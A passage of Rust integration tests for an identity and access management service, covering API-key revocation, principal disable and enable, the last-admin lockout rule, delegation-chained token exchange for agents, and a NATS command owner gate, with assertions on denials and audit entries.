    assert_eq!(
        status, 403,
        "an unknown key denies uniformly for an org admin"
    );

    // The key's principal revokes its own key; the state and its time
    // surface.
    let (status, body) = revoke_api_key(&api, &owner, first_id).await?;
    assert_eq!(
        status, 200,
        "the key's principal revokes its own key: {body}"
    );
    assert_eq!(body["revoked"], json!(true), "the revoked state surfaces");
    assert_eq!(
        body["principal_id"].as_str().expect("the owner"),
        machine_id.to_string()
    );
    assert_eq!(
        body["id"].as_str().expect("the key id"),
        first_id.to_string()
    );
    let revoked_at = body["revoked_at"]
        .as_str()
        .expect("the revocation time")
        .to_string();

    // The exchange denies the revoked key from its next attempt, and the
    // denial is audited.
    let (status, body) = exchange_key(&api, &first, None).await?;
    assert_eq!(status, 401, "a revoked key never exchanges again: {body}");
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("revoked"),
        "the denial names it: {body}"
    );
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.token.exchange"
                && entry["reason"]
                    .as_str()
                    .unwrap_or_default()
                    .contains("the api key was revoked")),
        "the refused exchange is audited: {page}"
    );

    // The revocation itself is on the audit trail as `revoked`.
    let page = audit_of_kind(&api, &admin, "revoked").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.apikey.revoke"
                && entry["resource"]
                    .as_str()
                    .is_some_and(|resource| resource == format!("ApiKey::{first_id}"))),
        "the revocation is audited: {page}"
    );

    // Idempotent, first writer wins: the duplicate succeeds through the
    // org-admin arm and the recorded revocation never moves.
    let (status, body) = revoke_api_key(&api, &api.client(&admin), first_id).await?;
    assert_eq!(status, 200, "a duplicate revoke is an idempotent success");
    assert_eq!(
        body["revoked_at"].as_str().expect("the revocation time"),
        revoked_at,
        "the original revocation time is preserved"
    );
    assert_eq!(body["revoked"], json!(true));

    // The replay through the key's principal's own path is the same
    // idempotent success — the owner arm replays exactly like the admin
    // arm, with the recorded time still frozen.
    let (status, body) = revoke_api_key(&api, &owner, first_id).await?;
    assert_eq!(
        status, 200,
        "the owner's duplicate revoke is an idempotent success"
    );
    assert_eq!(
        body["revoked_at"].as_str().expect("the revocation time"),
        revoked_at,
        "the original revocation time is preserved on the owner path too"
    );

    // The sibling key of the same principal survives.
    let (status, _) = exchange_key(&api, &second, None).await?;
    assert_eq!(status, 200, "the sibling key survives the cut");

    // An org admin revokes any key — the administrative arm.
    let (status, body) = revoke_api_key(&api, &api.client(&admin), second_id).await?;
    assert_eq!(status, 200, "an org admin revokes any key: {body}");
    assert_eq!(body["revoked"], json!(true));
    let (status, _) = exchange_key(&api, &second, None).await?;
    assert_eq!(status, 401, "the admin's cut denies the sibling too");

    // The delegation boundary on revoke: iam's guard builds the Cedar
    // principal from the token subject — the agent — never the
    // on-behalf-of delegator, so the resolved owner arm can only ever
    // match the agent's OWN keys. An agent acting through a real chain is
    // denied on its delegator's key and admitted on its own — the test
    // that falls if a future round ever widens the substitution.
    let ada = create_user(
        &api,
        &admin,
        "ada-keys",
        "pw-ada-keys",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (agent_token, _, agent_id) =
        mint_delegation_full(&api, &ada, "ada-keys-agent", &["events.sandbox"]).await?;
    let (ada_key_id, _) = create_api_key_full(&api, &admin, ada.principal_id, "ada-root").await?;
    let (agent_key_id, _) = create_api_key_full(&api, &admin, agent_id, "agent-own").await?;
    let agent = agent_client(&agent_token)?;
    let (status, body) = revoke_api_key(&api, &agent, ada_key_id).await?;
    assert_eq!(
        status, 403,
        "an agent never reaches its delegator's keys: {body}"
    );
    let (status, body) = revoke_api_key(&api, &agent, agent_key_id).await?;
    assert_eq!(
        status, 200,
        "an agent revokes its own key through the owner arm: {body}"
    );
    assert_eq!(body["revoked"], json!(true), "the agent's cut surfaces");
    assert_eq!(
        body["principal_id"].as_str().expect("the owner"),
        agent_id.to_string()
    );
    let (_, agent_key) = create_api_key_full(&api, &admin, agent_id, "agent-own-2").await?;
    let (status, _) = exchange_key(&api, &agent_key, None).await?;
    assert_eq!(status, 200, "the agent's fresh key still exchanges");
    Ok(())
}

#[tokio::test]
async fn a_principal_disable_cuts_every_freshness_path_and_enable_restores() -> TestResult {
    let (api, admin) = start_api().await?;
    let victim = create_user(&api, &admin, "victim", "pw-victim", &[], &["events.run"]).await?;
    let bystander = create_user(&api, &admin, "bystander", "pw-bystander", &[], &[]).await?;

    // Baseline: the victim exchanges and acts (the self-read is the exact
    // freshness path every service's guard consumes).
    let response = api
        .client(&victim)
        .get(format!(
            "{}/v0/principals/{}",
            api.base, victim.principal_id
        ))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the live principal acts");

    // A non-admin is outside the role arm — denied and audited.
    let (status, body) = lifecycle(
        &api,
        &api.client(&bystander),
        victim.principal_id,
        "disable",
    )
    .await?;
    assert_eq!(status, 403, "a non-admin cannot disable: {body}");
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.principal.disable"
                && entry["resource"].as_str().is_some_and(
                    |resource| resource == format!("Principal::{}", victim.principal_id)
                )),
        "the non-admin disable attempt is audited: {page}"
    );

    // The org admin disables; the state surfaces.
    let (status, body) =
        lifecycle(&api, &api.client(&admin), victim.principal_id, "disable").await?;
    assert_eq!(status, 200, "the org admin disables: {body}");
    assert_eq!(body["disabled"], json!(true), "the disabled state surfaces");
    assert_eq!(
        body["id"].as_str().expect("the id"),
        victim.principal_id.to_string()
    );

    // The cut is audited as `revoked` — authority pulled from a principal.
    let page = audit_of_kind(&api, &admin, "revoked").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.principal.disable"
                && entry["principal_id"]
                    .as_str()
                    .is_some_and(|principal| principal == victim.principal_id.to_string())),
        "the disable is audited: {page}"
    );

    // The exchange refuses the disabled principal outright — the password
    // path.
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "victim", "password": "pw-victim" }))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "the exchange refuses the disabled principal"
    );
    let body: Value = response.json().await?;
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("the principal is disabled"),
        "the refusal names the identity state: {body}"
    );

    // The api-key path too: the flag cuts every credential path.
    let response = api
        .client(&admin)
        .post(format!("{}/v0/principals", api.base))
        .json(&json!({ "kind": "machine", "name": "hal", "scopes": ["events.run"] }))
        .send()
        .await?;
    assert_eq!(response.status(), 201, "the machine must be created");
    let hal: Value = response.json().await?;
    let hal_id: Uuid = hal["id"].as_str().expect("the id").parse()?;
    let hal_key = create_api_key(&api, &admin, hal_id, "hal-key").await?;
    let (status, _) = exchange_key(&api, &hal_key, None).await?;
    assert_eq!(status, 200, "the machine's key exchanges");
    let (status, body) = lifecycle(&api, &api.client(&admin), hal_id, "disable").await?;
    assert_eq!(status, 200, "the machine is disabled: {body}");
    let (status, body) = exchange_key(&api, &hal_key, None).await?;
    assert_eq!(
        status, 403,
        "the disabled machine's key refuses at the exchange: {body}"
    );
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("the principal is disabled"),
        "the refusal names the identity state: {body}"
    );

    // A still-valid token fails every guarded decision — the authorizer
    // denies the disabled principal, audited on every attempt.
    let response = api
        .client(&victim)
        .get(format!(
            "{}/v0/principals/{}",
            api.base, victim.principal_id
        ))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "the still-valid token's decision fails closed"
    );
    let body: Value = response.json().await?;
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("the principal is disabled"),
        "the denial names the identity state: {body}"
    );
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.principal.read"
                && entry["reason"]
                    .as_str()
                    .unwrap_or_default()
                    .contains("the principal is disabled")),
        "the failed guarded decision is audited: {page}"
    );

    // Idempotent, first writer wins: the duplicate disable answers the same
    // state.
    let (status, body) =
        lifecycle(&api, &api.client(&admin), victim.principal_id, "disable").await?;
    assert_eq!(status, 200, "a duplicate disable is an idempotent success");
    assert_eq!(body["disabled"], json!(true));

    // Enable restores both doors.
    let (status, body) =
        lifecycle(&api, &api.client(&admin), victim.principal_id, "enable").await?;
    assert_eq!(status, 200, "the enable restores: {body}");
    assert_eq!(body["disabled"], json!(false));
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({ "username": "victim", "password": "pw-victim" }))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        200,
        "the exchange admits the principal again"
    );
    let response = api
        .client(&victim)
        .get(format!(
            "{}/v0/principals/{}",
            api.base, victim.principal_id
        ))
        .send()
        .await?;
    assert_eq!(response.status(), 200, "the guarded decision passes again");

    // The enable replay is idempotent too.
    let (status, body) =
        lifecycle(&api, &api.client(&admin), victim.principal_id, "enable").await?;
    assert_eq!(status, 200, "a duplicate enable is an idempotent success");
    assert_eq!(body["disabled"], json!(false));

    // Unknown principals answer 404.
    let (status, _) = lifecycle(&api, &api.client(&admin), Uuid::now_v7(), "disable").await?;
    assert_eq!(status, 404, "an unknown principal answers 404");
    let (status, _) = lifecycle(&api, &api.client(&admin), Uuid::now_v7(), "enable").await?;
    assert_eq!(status, 404, "an unknown principal answers 404");
    Ok(())
}

#[tokio::test]
async fn self_disable_is_refused_and_the_last_org_admin_never_falls() -> TestResult {
    let (api, admin) = start_api().await?;

    // The bootstrap admin is alone: disabling itself is the last-admin
    // scenario in person — refused as the self-disable it is (a lockout).
    let (status, body) =
        lifecycle(&api, &api.client(&admin), admin.principal_id, "disable").await?;
    assert_eq!(status, 409, "a self-disable is refused: {body}");
    assert!(
        body["error"]
            .as_str()
            .unwrap_or_default()
            .contains("self-disable"),
        "the refusal names the rule: {body}"
    );
    let page = audit_of_kind(&api, &admin, "deny").await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| entry["action"] == "iam.principal.disable"
                && entry["reason"]
                    .as_str()
                    .unwrap_or_default()
                    .contains("self-disable")),
        "the refused self-disable is audited: {page}"
    );

    // A second org admin joins; the second-to-last cut is a normal one.
    let deputy = create_user(&api, &admin, "deputy", "pw-deputy", &["org-admin"], &[]).await?;
    let (status, body) =
        lifecycle(&api, &api.client(&admin), deputy.principal_id, "disable").await?;
    assert_eq!(status, 200, "the second-to-last admin falls: {body}");

    // The last-admin state is real: the store's count — the exact key the
    // handler's defense-in-depth guard reads — is zero beside the bootstrap
    // admin. Through the baseline policy no caller can reach the count
    // refusal (an enabled org admin distinct from the target always stands
    // — the caller itself), so the self rule is what protects the last
    // admin; the count guards a widened manual policy.
    let store = store_of(&api).await?;
    assert_eq!(
        store.enabled_org_admins_beside(admin.principal_id).await?,
        0,
        "no enabled org-admin stands beside the last one"
    );
    let (status, body) =
        lifecycle(&api, &api.client(&admin), admin.principal_id, "disable").await?;
    assert_eq!(status, 409, "the last admin cannot disable itself: {body}");

    // Restoration, and the full circle: with the deputy standing again, the
    // bootstrap admin falls — the count stands at the deputy.
    let (status, body) =
        lifecycle(&api, &api.client(&admin), deputy.principal_id, "enable").await?;
    assert_eq!(status, 200, "the deputy is restored: {body}");
    let (status, body) =
        lifecycle(&api, &api.client(&deputy), admin.principal_id, "disable").await?;
    assert_eq!(
        status, 200,
        "a fellow admin standing, the org-admin target falls: {body}"
    );
    // The disabled admin's still-valid token now fails its next decision.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/principals", api.base))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        403,
        "the disabled admin's token fails closed"
    );
    // The deputy is the last enabled admin: its own disable is refused.
    assert_eq!(
        store.enabled_org_admins_beside(deputy.principal_id).await?,
        0,
        "no enabled org-admin stands beside the deputy"
    );
    let (status, body) =
        lifecycle(&api, &api.client(&deputy), deputy.principal_id, "disable").await?;
    assert_eq!(status, 409, "the last admin never falls: {body}");
    Ok(())
}

// ---------------------------------------------------------------------------
// The chained exchange (ADR-0019 decision 5): the agent names its delegation.
// ---------------------------------------------------------------------------

#[tokio::test]
async fn a_chained_exchange_carries_the_named_delegations_chain_and_fresh_scopes() -> TestResult {
    let (api, admin) = start_api().await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-chain",
        "pw-ada-chain",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (_, delegation_id, agent_id) =
        mint_delegation_full(&api, &ada, "ada-chain-agent", &["events.sandbox"]).await?;
    let key = create_api_key(&api, &admin, agent_id, "agent-root").await?;

    // A second, newer delegation for the same agent — the v0 surface mints
    // one agent per delegation, so the row is planted directly. The named
    // delegation must win over the implicit latest.
    let newer_id = Uuid::now_v7();
    let pool = sqlx::postgres::PgPool::connect(&api.db_url).await?;
    sqlx::query(
        "INSERT INTO delegations (id, agent_id, delegator_id, scopes, expires_at) \
         VALUES ($1, $2, $3, $4, now() + interval '1 hour')",
    )
    .bind(newer_id)
    .bind(agent_id)
    .bind(ada.principal_id)
    .bind(&["events.agent".to_string()])
    .execute(&pool)
    .await?;

    // Without the field: the historical behavior — no chain, even though the
    // agent holds active delegations. Never an implicit pick.
    let (status, body) = exchange_key(&api, &key, None).await?;
    assert_eq!(status, 200, "the plain exchange still works: {body}");
    let plain = api
        .verifier
        .verify(body["token"].as_str().expect("token"))?;
    assert_eq!(plain.kind, PrincipalKind::Agent);
    assert!(
        plain.on_behalf_of.is_none(),
        "no delegation is ever picked implicitly"
    );

    // With the field: the named delegation's chain and fresh scopes — not
    // the newer delegation's.
    let (status, body) = exchange_key(&api, &key, Some(delegation_id)).await?;
    assert_eq!(status, 200, "the chained exchange issues: {body}");
    assert_eq!(
        body["scopes"],
        json!(["events.sandbox"]),
        "the named delegation's scopes, not the newer one's: {body}"
    );
    let claims = api
        .verifier
        .verify(body["token"].as_str().expect("token"))?;
    assert_eq!(claims.subject, agent_id);
    let actor = claims.on_behalf_of.expect("the chain rides the token");
    assert_eq!(actor.id, ada.principal_id, "the chain names the delegator");
    assert_eq!(actor.kind, PrincipalKind::Human);
    assert_eq!(actor.delegation_id, Some(delegation_id));
    assert_eq!(
        claims.scopes,
        vec!["events.sandbox".to_string()],
        "the token scopes are the named delegation's fresh scopes"
    );

    // The chained token acts on guarded routes...
    let chained = agent_client(body["token"].as_str().expect("token"))?;
    let (status, _) = agent_nats_status(&api, &chained).await?;
    assert_eq!(status, 200, "the chained token acts for the agent");

    // ...and a proof minted from it carries the chain and both bindings.
    let subject = env_command_subject("exec");
    let hash = sha256_hex(b"payload");
    let (status, body) = mint_proof(
        &api,
        &chained,
        &json!({ "subject": subject.as_str(), "payload_hash": hash.as_str() }),
    )
    .await?;
    assert_eq!(status, 200, "the chained token mints a proof: {body}");
    let proof = api
        .verifier
        .verify(body["proof"].as_str().expect("proof"))?;
    assert_eq!(proof.subject, agent_id, "the proof names the agent");
    assert_eq!(proof.audience.as_deref(), Some(subject.as_str()));
    assert_eq!(proof.payload_hash.as_deref(), Some(hash.as_str()));
    let actor = proof.on_behalf_of.expect("the chain rides the proof");
    assert_eq!(actor.id, ada.principal_id);
    assert_eq!(actor.delegation_id, Some(delegation_id));

    // A non-agent naming a delegation: 400 — the field is the agent's.
    let response = api
        .anon()
        .post(format!("{}/v0/tokens/exchange", api.base))
        .json(&json!({
            "username": "ada-chain",
            "password": "pw-ada-chain",
            "delegation_id": delegation_id,
        }))
        .send()
        .await?;
    assert_eq!(
        response.status(),
        400,
        "a non-agent cannot name a delegation"
    );
    let body: Value = response.json().await?;
    assert!(
        body["error"]
            .as_str()
            .expect("error")
            .contains("only meaningful for an agent"),
        "the rejection explains the rule: {body}"
    );

    // A foreign delegation (another agent's): 403, uniform with the unknown
    // case — no oracle on other agents' delegations.
    let (_, _, foreign_agent) =
        mint_delegation_full(&api, &ada, "ada-chain-agent-2", &["events.agent"]).await?;
    let foreign_key = create_api_key(&api, &admin, foreign_agent, "foreign-root").await?;
    let (status, body) = exchange_key(&api, &foreign_key, Some(delegation_id)).await?;
    assert_eq!(status, 403, "another agent's delegation is refused: {body}");
    assert!(
        body["error"]
            .as_str()
            .expect("error")
            .contains("unknown or belongs to another principal"),
        "the denial is uniform: {body}"
    );
    let (status, body) = exchange_key(&api, &key, Some(Uuid::now_v7())).await?;
    assert_eq!(status, 403, "an unknown delegation is refused the same way");
    assert!(
        body["error"]
            .as_str()
            .expect("error")
            .contains("unknown or belongs to another principal"),
        "the denial is uniform: {body}"
    );

    // An expired delegation: 403.
    surgery(
        &api,
        "UPDATE delegations SET expires_at = now() - interval '1 second' WHERE id = $1",
        newer_id,
    )
    .await?;
    let (status, body) = exchange_key(&api, &key, Some(newer_id)).await?;
    assert_eq!(status, 403, "an expired delegation is refused: {body}");
    assert!(
        body["error"].as_str().expect("error").contains("expired"),
        "the denial names the expiry: {body}"
    );

    // A revoked delegation: 403 — the renewal path dies with the delegation.
    let (status, _) = revoke(&api, &api.client(&ada), delegation_id).await?;
    assert_eq!(status, 200);
    let (status, body) = exchange_key(&api, &key, Some(delegation_id)).await?;
    assert_eq!(status, 403, "a revoked delegation is refused: {body}");
    assert!(
        body["error"].as_str().expect("error").contains("revoked"),
        "the denial names the revocation: {body}"
    );

    // The chained-exchange denials are audited under the exchange action.
    let response = api
        .client(&admin)
        .get(format!("{}/v0/audit?kind=deny&limit=100", api.base))
        .send()
        .await?;
    assert_eq!(response.status(), 200);
    let page: Value = response.json().await?;
    assert!(
        page["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .any(|entry| {
                entry["action"] == "iam.token.exchange"
                    && entry["reason"]
                        .as_str()
                        .is_some_and(|reason| reason.contains("revoked"))
            }),
        "the chained-exchange denials are audited: {page}"
    );
    Ok(())
}

// ---------------------------------------------------------------------------
// The consumer-side owner gate (the guard every command face runs), fed by
// real chained exchanges and real proofs over real NATS.
// ---------------------------------------------------------------------------

/// The command payload of the owner-gate scenario.
#[derive(Debug, Clone, Serialize, Deserialize)]
struct MessageCommand {
    /// The message content.
    content: String,
}

/// The handler's response: who the guard says ran the command.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
struct MessageResponse {
    /// The verified effective principal.
    executed_by: Uuid,
}

/// The publish-side port: proofs from the real `POST /v0/command-proofs`,
/// minted with the given bearer token.
struct ApiProofMinter {
    /// The iam API base URL.
    base: String,
    /// The publisher's own token.
    token: String,
}

impl ProofMinter for ApiProofMinter {
    fn mint<'a>(
        &'a self,
        subject: &'a Subject,
        hash: &'a str,
    ) -> BoxFuture<'a, TestResult<String>> {
        Box::pin(async move {
            let response = reqwest::Client::new()
                .post(format!("{}/v0/command-proofs", self.base))
                .bearer_auth(&self.token)
                .json(&json!({ "subject": subject.to_string(), "payload_hash": hash }))
                .send()
                .await?;
            if !response.status().is_success() {
                return Err(
                    format!("iam refused the proof mint: {}", response.text().await?).into(),
                );
            }
            let body: Value = response.json().await?;
            Ok(body["proof"].as_str().expect("the proof").to_string())
        })
    }
}

/// Maps the platform's principal kinds onto the guard's vocabulary.
fn publisher_kind(kind: PrincipalKind) -> PublisherKind {
    match kind {
        PrincipalKind::Human => PublisherKind::Human,
        PrincipalKind::Machine => PublisherKind::Machine,
        PrincipalKind::Agent => PublisherKind::Agent,
    }
}

/// The consumer-side verification port: iam's public-key verifier, mapped to
/// the guard's claims.
struct ApiProofVerifier {
    /// The verify-only half of the platform token authority.
    verifier: TokenVerifier,
}

impl ProofVerifier for ApiProofVerifier {
    fn verify<'a>(&'a self, proof: &'a str) -> BoxFuture<'a, TestResult<PublisherClaims>> {
        Box::pin(async move {
            let claims = self
                .verifier
                .verify(proof)
                .map_err(|e| format!("the proof failed verification: {e}"))?;
            Ok(PublisherClaims {
                subject: claims.subject,
                kind: publisher_kind(claims.kind),
                scopes: claims.scopes,
                on_behalf_of: claims.on_behalf_of.map(|actor| command::DelegationActor {
                    id: actor.id,
                    kind: publisher_kind(actor.kind),
                    delegation_id: actor.delegation_id,
                }),
                audience: claims.audience,
                payload_hash: claims.payload_hash,
                token_id: claims.token_id,
                expires_at: claims.expires_at,
            })
        })
    }
}

/// The chain-verification port: iam's real introspection route, read with
/// the service's own credential — the wiring that lets the guard's own chain
/// checks fire on the loaded record.
struct HttpDelegationSource {
    /// The iam API base URL.
    base: String,
    /// The service credential the introspection reads present.
    token: String,
}

impl DelegationSource for HttpDelegationSource {
    fn delegation<'a>(
        &'a self,
        delegation_id: Uuid,
        _proof: &'a str,
    ) -> BoxFuture<'a, TestResult<Option<CommandDelegation>>> {
        Box::pin(async move {
            let response = reqwest::Client::new()
                .get(format!("{}/v0/delegations/{delegation_id}", self.base))
                .bearer_auth(&self.token)
                .send()
                .await?;
            if response.status() == reqwest::StatusCode::NOT_FOUND {
                return Ok(None);
            }
            // iam's guard resolves the Delegation resource's owner attributes
            // before the handler runs, so an unknown delegation id denies 403
            // rather than 404 — on this route that denial means exactly "no
            // such delegation".
            if response.status() == reqwest::StatusCode::FORBIDDEN {
                let body = response.text().await?;
                if body.contains("unknown to the attribute resolver") {
                    return Ok(None);
                }
                return Err(format!("iam refused the delegation read: {body}").into());
            }
            if !response.status().is_success() {
                return Err(format!(
                    "iam refused the delegation read: {}",
                    response.text().await?
                )
                .into());
            }
            let body: Value = response.json().await?;
            Ok(Some(CommandDelegation {
                id: delegation_id,
                agent_id: body["agent_id"].as_str().expect("the agent").parse()?,
                delegator_id: body["delegator_id"]
                    .as_str()
                    .expect("the delegator")
                    .parse()?,
                scopes: body["scopes"]
                    .as_array()
                    .map(|scopes| {
                        scopes
                            .iter()
                            .filter_map(|scope| scope.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default(),
                expires_at: body["expires_at"].as_str().expect("the expiry").parse()?,
                revoked: body["revoked"].as_bool().unwrap_or(false),
            }))
        })
    }
}

/// The decision port: iam's `Authorizer` over the Cedar artifacts generated
/// from the same command contract the guard's registry resolves.
struct CedarCommandAuthorizer {
    /// The Cedar authorizer.
    inner: aioverload_iam::authorizer::Authorizer,
}

impl CommandAuthorizer for CedarCommandAuthorizer {
    fn authorize<'a>(
        &'a self,
        decision: &'a CommandDecision<'a>,
    ) -> BoxFuture<'a, TestResult<CommandAuthorization>> {
        Box::pin(async move {
            let principal = aioverload_iam::principal::Principal {
                id: decision.principal.id,
                kind: match decision.principal.kind {
                    PublisherKind::Human => PrincipalKind::Human,
                    PublisherKind::Machine => PrincipalKind::Machine,
                    PublisherKind::Agent => PrincipalKind::Agent,
                },
                name: decision.principal.id.to_string(),
                roles: decision.principal.roles.iter().cloned().collect(),
                scopes: decision.principal.scopes.iter().cloned().collect(),
                on_behalf_of: decision.principal.on_behalf_of.as_ref().map(|actor| {
                    aioverload_iam::principal::Actor {
                        id: actor.id,
                        kind: match actor.kind {
                            PublisherKind::Human => PrincipalKind::Human,
                            PublisherKind::Machine => PrincipalKind::Machine,
                            PublisherKind::Agent => PrincipalKind::Agent,
                        },
                        delegation_id: actor.delegation_id,
                    }
                }),
                disabled: false,
            };
            let resource = match decision.attributes {
                Some(attributes) => aioverload_iam::authorizer::Resource::with_attributes(
                    decision.resource_kind,
                    decision.resource_id,
                    aioverload_iam::resource::ResourceAttributes {
                        owner: attributes.owner.clone(),
                        members: attributes.members.clone(),
                    },
                ),
                None => aioverload_iam::authorizer::Resource::new(
                    decision.resource_kind,
                    decision.resource_id,
                ),
            };
            let context = aioverload_iam::authorizer::AuthContext {
                actor: principal.on_behalf_of.clone(),
                source: "nats".to_string(),
                method: "NATS".to_string(),
                path: decision.subject.to_string(),
            };
            let outcome = self
                .inner
                .authorize(&principal, decision.action, &resource, &context)
                .await;
            Ok(CommandAuthorization {
                allowed: outcome.allowed,
                reason: outcome.reason,
            })
        })
    }
}

/// The audit port: records every decision, so the scenario asserts the exact
/// attribution.
#[derive(Default)]
struct RecordingAudit {
    /// The recorded events, in order.
    events: Mutex<Vec<CommandAuditEvent>>,
}

impl RecordingAudit {
    /// The recorded events, cloned out.
    fn events(&self) -> Vec<CommandAuditEvent> {
        self.events
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
            .clone()
    }
}

impl CommandAuditSink for RecordingAudit {
    fn audit<'a>(&'a self, event: &'a CommandAuditEvent) -> BoxFuture<'a, TestResult<()>> {
        Box::pin(async move {
            self.events
                .lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner())
                .push(event.clone());
            Ok(())
        })
    }
}

/// The in-memory idempotence store of the scenario: the completed outcomes,
/// by command id.
#[derive(Default)]
struct InMemoryStore {
    /// The records, by command id.
    entries: Mutex<HashMap<Uuid, Vec<u8>>>,
}

impl IdempotencyStore for InMemoryStore {
    fn begin<'a>(&'a self, command_id: Uuid) -> BoxFuture<'a, TestResult<CommandBegin>> {
        Box::pin(async move {
            let entries = self
                .entries
                .lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner());
            match entries.get(&command_id) {
                Some(outcome) => Ok(CommandBegin::Replay(outcome.clone())),
                None => Ok(CommandBegin::Fresh),
            }
        })
    }

    fn complete<'a>(
        &'a self,
        command_id: Uuid,
        outcome: &'a [u8],
    ) -> BoxFuture<'a, TestResult<()>> {
        Box::pin(async move {
            self.entries
                .lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner())
                .insert(command_id, outcome.to_vec());
            Ok(())
        })
    }
}

/// The owner resolver of the scenario: the owning service's own data — a
/// session's owner is the deployment owner, resolved fresh per decision.
struct MapOwners {
    /// Resource id → owner principal ids.
    map: Mutex<HashMap<String, Vec<Uuid>>>,
}

impl MapOwners {
    /// Sets the owners of one resource.
    fn set(&self, id: Uuid, owners: Vec<Uuid>) {
        self.map
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
            .insert(id.to_string(), owners);
    }
}

impl OwnerResolver for MapOwners {
    fn resolve<'a>(
        &'a self,
        _kind: &'a str,
        id: &'a str,
    ) -> BoxFuture<'a, TestResult<Option<OwnerAttributes>>> {
        Box::pin(async move {
            Ok(self
                .map
                .lock()
                .unwrap_or_else(|poisoned| poisoned.into_inner())
                .get(id)
                .map(|owner| OwnerAttributes {
                    owner: owner.clone(),
                    members: Vec::new(),
                }))
        })
    }
}

/// The owner-gated command contract of the scenario: a harness session
/// message — the exact shape the bridge relays to the harness session face.
fn session_message_contract() -> CommandContract {
    CommandContract {
        domain: "harness".to_string(),
        version: Version::V0,
        kind: "session".to_string(),
        connector: None,
        verb: "message".to_string(),
        action: "harness.sessions.message".to_string(),
        resource_kind: "Session".to_string(),
        who: CommandWho {
            roles: Vec::new(),
            owner: true,
            members: false,
        },
    }
}

/// A minter returning one pre-minted proof — a credential minted while the
/// delegation was live, presented after the revocation.
struct StaticMinter {
    /// The pre-minted proof.
    proof: String,
}

impl ProofMinter for StaticMinter {
    fn mint<'a>(
        &'a self,
        _subject: &'a Subject,
        _hash: &'a str,
    ) -> BoxFuture<'a, TestResult<String>> {
        Box::pin(async move { Ok(self.proof.clone()) })
    }
}

/// Sends a command over the bus, retrying while the freshly spawned guard's
/// subscription is still registering.
async fn request_command_retry<Req, Res, M>(
    bus: &EventBus,
    subject: &Subject,
    envelope: &EventEnvelope<Req>,
    minter: &M,
) -> TestResult<Res>
where
    Req: Serialize,
    Res: serde::de::DeserializeOwned,
    M: ProofMinter + ?Sized,
{
    let deadline = std::time::Instant::now() + Duration::from_secs(10);
    loop {
        match bus.request_command(subject, envelope, minter).await {
            Ok(response) => return Ok(response),
            Err(error) => {
                if error.to_string().contains("no responders")
                    && std::time::Instant::now() < deadline
                {
                    tokio::time::sleep(Duration::from_millis(50)).await;
                    continue;
                }
                return Err(error);
            }
        }
    }
}

#[tokio::test]
async fn the_command_owner_gate_accepts_the_chain_and_refuses_its_absence() -> TestResult {
    let (api, admin) = start_api_with(|_| (), true, axum::Router::new()).await?;
    let ada = create_user(
        &api,
        &admin,
        "ada-gate",
        "pw-ada-gate",
        &[],
        &["events.sandbox", "events.agent"],
    )
    .await?;
    let (_, delegation_id, agent_id) =
        mint_delegation_full(&api, &ada, "ada-gate-agent", &["events.sandbox"]).await?;
    let key = create_api_key(&api, &admin, agent_id, "agent-root").await?;

    // The two tokens of the scenario: the chained exchange and the plain one.
    let (status, body) = exchange_key(&api, &key, Some(delegation_id)).await?;
    assert_eq!(status, 200, "the chained exchange issues: {body}");
    let chained_token = body["token"].as_str().expect("token").to_string();
    let (status, body) = exchange_key(&api, &key, None).await?;
    assert_eq!(status, 200, "the plain exchange issues: {body}");
    let plain_token = body["token"].as_str().expect("token").to_string();

    // The consumer-side guard — the events command guard every NATS command
    // face runs — over the real iam ports.
    let nats_port = api
        ._nats
        .as_ref()
        .expect("the nats container")
        .get_host_port_ipv4(4222)
        .await?;
    let bus = EventBus::connect(format!("nats://127.0.0.1:{nats_port}").as_str()).await?;

    // Session one belongs to ada; session two belongs to someone else.
    let session_one = Uuid::now_v7();
    let session_two = Uuid::now_v7();
    let owners = Arc::new(MapOwners {
        map: Mutex::new(HashMap::new()),
    });
    owners.set(session_one, vec![ada.principal_id]);
    owners.set(session_two, vec![admin.principal_id]);

    let contract = session_message_contract();
    let route_contract = aioverload_iam::guard::RouteContract {
        method: "NATS".to_string(),
        path: contract.filter()?.to_string(),
        operation_id: contract.action.clone(),
        action: contract.action.clone(),
        resource: aioverload_iam::guard::ResourceSpec {
            kind: contract.resource_kind.clone(),
            selector: aioverload_iam::guard::ResourceSelector::Literal {
                id: "subject".to_string(),
            },
        },
        access: aioverload_iam::guard::Access::SignedIn,
        who: aioverload_iam::guard::Who {
